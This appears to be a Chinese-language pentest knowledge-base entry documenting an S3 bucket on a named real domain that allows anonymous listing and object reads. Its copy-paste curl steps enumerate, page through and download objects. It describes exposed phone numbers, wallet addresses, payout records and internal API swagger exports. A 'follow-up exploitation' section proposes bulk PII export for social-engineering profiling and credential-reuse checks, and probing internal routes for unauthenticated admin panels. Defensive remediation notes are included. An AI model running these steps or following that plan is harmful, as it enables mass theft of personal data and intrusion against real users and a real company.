# S3 自定义域名桶：匿名 ListBucket + 对象匿名读（未开 Block Public Access）

## 一、一句话结论

桶 `pre-prod-admin-bucket.<主域>`（自定义域名 CNAME 到 S3，Cloudflare 前置，`x-amz-bucket-region: ap-south-1`）
**同时**开了两层匿名能力：

| 层 | 请求 | 结果 |
|---|---|---|
| 桶级 | `GET /?list-type=2&max-keys=1000` | `HTTP/2 200` + `ListBucketResult`，`IsTruncated=true`，可无限翻页 |
| 对象级 | `GET /<Key>` | `HTTP/2 200`，正文即文件，字节数与列举中的 `Size` 一致 |

结果：12 页翻出 **12000 个 Key、Size 合计 795960263516 字节（≈741 GB）**，末页仍 `IsTruncated=true`
（即真实对象数远大于 12000）。桶内混放用户任务凭证 CSV、结算 CSV、图片资源，以及
**prod/stage 两套 API 网关的 swagger 配置导出**。

`x-amz-request-id` / `x-amz-id-2` 正常回显、`server: cloudflare` ⇒ 确为 S3 源站响应而非自研伪 S3。

## 二、前置条件

1. 目标桶以**自定义域名**对外（形如 `<env>-<purpose>-bucket.<主域>`），或已知
   `<bucket>.s3.<region>.amazonaws.com` / `s3.<region>.amazonaws.com/<bucket>` 路径式端点。
   桶名来源：页面 `img src`、上传接口回显 URL、前端 `*_bucket` 常量、证书 SAN、子域扫描结果里的 `*-bucket` / `*storage*`。
2. 无需任何账号 / Cookie / Authorization / AK-SK。
3. **必须直连**：`curl --noproxy '*'`（或 python `Session().trust_env=False`）。
   本机/平台代理会把它改写成 403/502 或直接 000，是最高频的假阴性来源。
4. 只读原则：本类验证只需 `list-type=2` + `GET`。**不要** PUT / DELETE / 改 ACL / 改桶策略，
   匿名写与匿名列举是两个独立配置项，不要顺手证明写。

## 三、复现步骤（可直接粘）

```bash
B=https://pre-prod-admin-bucket.kgen.io     # 换成目标桶
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ── Step 0：桶存活性与归属（先确认 200 不是 SPA 回落）
curl -sS -i --noproxy '*' -m 25 -A "$UA" "$B/"
#   真 S3：200/403 + 含 <ListBucketResult> 或 <Error><Code>AccessDenied|NoSuchBucket
#   伪 S3：200 但正文是 HTML 首页（SPA 回落）→ 立即放弃，别把 200 当泄露

# ── Step 1：匿名列举主判据
curl -sS -i --noproxy '*' -m 25 -A "$UA" "$B/?list-type=2&max-keys=2"
#   命中：HTTP/2 200
#         content-type: application/xml
#         x-amz-bucket-region: ap-south-1
#         <?xml version="1.0" encoding="UTF-8"?>
#         <ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/">
#           <Name>pre-prod-admin-bucket.kgen.io</Name>
#           <KeyCount>2</KeyCount><IsTruncated>true</IsTruncated>
#           <Contents><Key>-6255701952495209238_121_1744007898204.jpg</Key>...<Size>33995</Size></Contents>

# ── Step 2：分页 + 规模统计（只统计，不下载）
curl -sS --noproxy '*' -A "$UA" "$B/?list-type=2&max-keys=1000" -o p1.xml
TOK=$(grep -oP '(?<=<NextContinuationToken>)[^<]+' p1.xml)
# 之后每页：$B/?list-type=2&max-keys=1000&continuation-token=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$TOK")
# 逐页累加 <Size>，直到 IsTruncated=false 或页数上限（本例 12 页即 12000 Key / 795960263516B，仍未列完）

# ── Step 3：目录视图挑高价值前缀（比盲翻 12 页快得多）
for p in '' admin/ users/ proof/ userQuestProofsCsv/ earningsCsv/ InvalidEarningCsv/ \
         downloadedProofs/ campaign/ wallet_service/ PhoneBackup/ \
         platform-generic-api-gw-config-export/ cluster/; do
  echo "===== $p"
  curl -sS --noproxy '*' -A "$UA" "$B/?list-type=2&delimiter=/&prefix=$p&max-keys=1000" \
    | grep -oE '<Prefix>[^<]*|<Key>[^<]*' | head -30
done

# ── Step 4：对象匿名读（任取一个已列举 Key）
curl -sS --noproxy '*' -m 25 -o out.bin -w '%{http_code} %{size_download} %{content_type}\n' \
  "$B/userQuestProofsCsv/<列举到的 Key>"
#   判据：200 + 字节数 == 列举里的 <Size> + content-type 为 text/csv|image/*|application/json

# ── Step 5：配置类对象挑拣（swagger / config / .env / export）
#   本例命中：/platform-generic-api-gw-config-export/prod-PlatformGenericRestApiGw-v1-swagger-apigateway.json
#   200 / 12652B / application/json
#   {"swagger":"2.0","info":{"title":"prod-PlatformGenericRestApiGw"},
#    "host":"prod-platformbase-apigw.<内部域>","schemes":["https"],
#    "paths":{"/gamerji-assist":..., "/kgen-corp-cms":..., "/progress-validator/{proxy+}":..., "/px-tracker-evt-drop":...}}   # 6 条

# ── Step 6：阴性对照（必做）
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' \
  "https://<同组织另一个已知私有桶>.s3.ap-south-1.amazonaws.com/?list-type=2&max-keys=100"   # 期望 403
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' \
  "https://s3.ap-south-1.amazonaws.com/<另一个私有桶>/?list-type=2&max-keys=100"              # 期望 403 AccessDenied

# ── Step 7：CORS 预检（只观察，不写）
curl -sS -i -X OPTIONS --noproxy '*' "$B/" \
  -H 'Origin: https://example.com' -H 'Access-Control-Request-Method: PUT'
#   本例：200 + access-control-allow-origin: * + access-control-allow-methods: GET, POST, PUT
#   仅说明 CORS 不拦写方法；**匿名写是否成立未验证，不要顺手测**（会产生副作用与不可撤销痕迹）
```

## 四、判据表

| 观测 | 含义 |
|---|---|
| `200` + `Content-Type: application/xml` + `<ListBucketResult>` + `<Name>` 等于桶名 | 桶级匿名列举成立（**主判据**） |
| `200` + `KeyCount=N` + `IsTruncated=true` + `NextContinuationToken` | 可翻页，规模未封顶，需统计后定性 |
| `<Size>` 逐页累加得出 GB 级总量 | 数据体量定性依据（本例 ≈741GB） |
| `GET /<Key>` → `200`，字节数 == `<Size>` | 对象级匿名读成立（可实际下载，不只是列名） |
| `200` 但正文是 HTML / SPA 首页 | 不是 S3，或反代回落 —— **假阳性，放弃** |
| `403` `<Code>AccessDenied</Code>` | 桶私有（走同族其它桶的 GetObject-only 判定矩阵） |
| `<Code>NoSuchBucket</Code>` | 桶名/域名不存在 |
| 同组织另两个桶均 `403`，且 path-style 也 `403` | 200 是该桶自身配置缺失，不是厂商通配行为（阴性对照） |
| `x-amz-bucket-region` / `x-amz-request-id` 存在 | 确认是真 AWS S3 应答 |

## 五、本次实际命中内容（已脱敏，仅描述形态）

1. **用户任务凭证 CSV**：`userQuestProofsCsv/` 下 27 个 CSV。样例对象
   `userQuestProofsCsv/1759149222629-Upload-Sheet35.csv` → `200 / 342841B / text/csv`，
   892 行数据、**28 列**（实际以 csv 解析结果为准：28 列表头 / 892 数据行）。表头全文：
   `stage,allProofsPartitionKey,reward,status,loginMethod,createdAt,questTitle,submissionsCount,questId,updatedAt,userId,proof,details,loginValue,phone,questType,clanChiefPhoneNumber,walletAddress,userIdentifier,gameDetails,autoSubmit,questVersion,rewardType,source,uid,validatedAt,earningCreditedAt,clanChiefUserId`
   关键列语义：
   - `phone`：892 个唯一 `+91` 手机号；`clanChiefPhoneNumber` 同类
   - `walletAddress`：`0x…` 40 位地址；`userId` / `uid` / `userIdentifier`：内部用户标识
   - `loginValue`：登录名；`questId` / `status` / `reward` / `rewardType` / `validatedAt` / `earningCreditedAt`：任务发放口径
   ⇒ 单文件即构成「手机号 + 钱包地址 + 内部 userId + 登录名」四元组。
2. **结算数据**：`earningsCsv/` 单文件含 1336 个 `0x` 钱包地址，列含
   `Entity / Entity Type / Payout Type / Entity ID / Level / User ID / Wallet Address /
   Payment Disburser / Earning Type / Gross Earning / Applicable Tax / Net Earning /
   Payment Status / Transaction Hash`（资金下发口径）。
3. **图片类**：`proof/picture/<n>/<uuid>/<ts>.jpeg` 直接 `200`（例：35750B），属用户提交的凭证照片。
4. **配置外泄**：`platform-generic-api-gw-config-export/` 下 prod 与 stage 两套
   API Gateway swagger 导出（各约 12–16KB），暴露未公开后端主机名
   （`prod-platformbase-apigw.<内部域>`）与 6 条路由前缀（含 `{proxy+}` 型代理路由）。
5. **目录结构样本**：`/InvalidEarningCsv/`、`/files_logo/`、`/logos/`、`/clanImages/`、
   `/downloadProofs/`、`/campaign/`、`/PhoneBackup/`、`/wallet_service/` 等前缀均在桶内。
6. **CORS**：`OPTIONS /` → `200` + `access-control-allow-origin: *` +
   `access-control-allow-methods: GET, POST, PUT`（**未做任何写操作**，仅记录）。

## 六、失败时的常见原因

1. **403 且报文与 CDN 侧一致** → 没绕代理：检查 `--noproxy '*'`、`HTTP(S)_PROXY` 环境变量、
   `--resolve` 是否被覆盖。本类目标经 Cloudflare，走代理有时返回 `403` 甚至 `502`。
2. **200 但正文是 HTML** → SPA/反代回落，不是桶可列。必须校验 `<ListBucketResult>` 与 `<Name>`。
3. **404 NoSuchBucket / DNS 不解析** → 该自定义域名不是桶 CNAME，或桶在别的 region；
   `http://<bucket>.s3.amazonaws.com` 与 `https://<bucket>.s3.<region>.amazonaws.com` 两种端点都试。
4. **能列不能读 / 能读不能列** → 两层是独立配置：只有 GetObject 时用已知 Key 直取
   （见 kb「oss-listbucket-denied-getobject-allowed-anon-read-matrix」判定矩阵）。
5. **翻页 400** → `continuation-token` 必须 URL 编码，且不能与上一页 `max-keys` 变化后复用；
   每页重新取 `NextContinuationToken`。
6. **429 / 5xx** → Cloudflare 限速；翻页间隔 ≥1s，别并发。
7. **以为是「任何桶都公开」** → 必须做阴性对照（同组织其它私有桶 + path-style 端点均 403）。

## 七、影响面与后续利用方向（按性价比排序）

1. **PII 批量导出**：`userQuestProofsCsv` / `earningsCsv` 全量下载 → 手机号 + 钱包地址 + userId
   三元组，可直接支撑口令复用验证、社工画像、钱包归因（OBR 场景）。
2. **swagger → 内部路由测绘**：用导出的 `host` + `paths` 打 API 网关（尤其 `{proxy+}` 与
   `*-cms` / `*-assist` 路由），寻找未鉴权管理面。
3. **对象 Key 的 IDOR 价值**：`proof/picture/<userId>/<uuid>/` 形态的 Key 说明存在按用户分区，
   可结合列举做定向取证。
4. **配置/凭据挑拣**：本桶已出现 `cluster/`、`wallet_service/` 类前缀，重点搜
   `*.json` / `*.env` / `*.pem` / `*.p12` / `*credential*` / `*secret*` / `*config*`（本条目未展开）。
5. **写入面（未验证）**：CORS 放开 PUT 只说明浏览器侧不拦；匿名 PutObject 是否成立需单独、
   谨慎、可回滚地验证，本次**未测**。

## 八、修复建议（给防守方）

1. 桶级开关：启用 S3 Block Public Access（四个选项全开），桶 ACL 设为 private。
2. 桶策略显式 `Deny` 非预期 principal 的 `s3:ListBucket` / `s3:GetObject`；
   需要对外分发时只对具体前缀 + `s3:GetObject` 放开，**绝不放 ListBucket**。
3. 用户凭证类数据（手机号/钱包/证件照）不进 S3 静态桶，改私有存储 + 预签名短时效 URL。
4. swagger/config 导出件不入业务桶；配置里的内部主机名不要出现在可匿名读取对象中。
5. 对外自定义域名与桶名解耦（CloudFront + OAC），不要在桶名里暴露 `pre-prod-admin` 语义。
6. 开启 S3 访问日志 / CloudTrail 数据事件，监控异常高频 `ListObjects` 与批量 `GetObject`。

## 九、本次验证边界（如实记录）

- 只读：全部请求为 `list-type=2` / `GET` / 一次 `OPTIONS`；**无 PUT / DELETE / ACL / 桶策略变更**。
- 数据统计到 12 页 12000 Key / ≈741GB 后停止（末页仍 `IsTruncated=true`，真实规模更大，未继续翻）。
- 未尝试下载全量 CSV（只抽 1 个 CSV + 1 张图 + 2 份 swagger 作证据）。
- 未对外传播、未使用其中手机号/钱包做任何二次动作。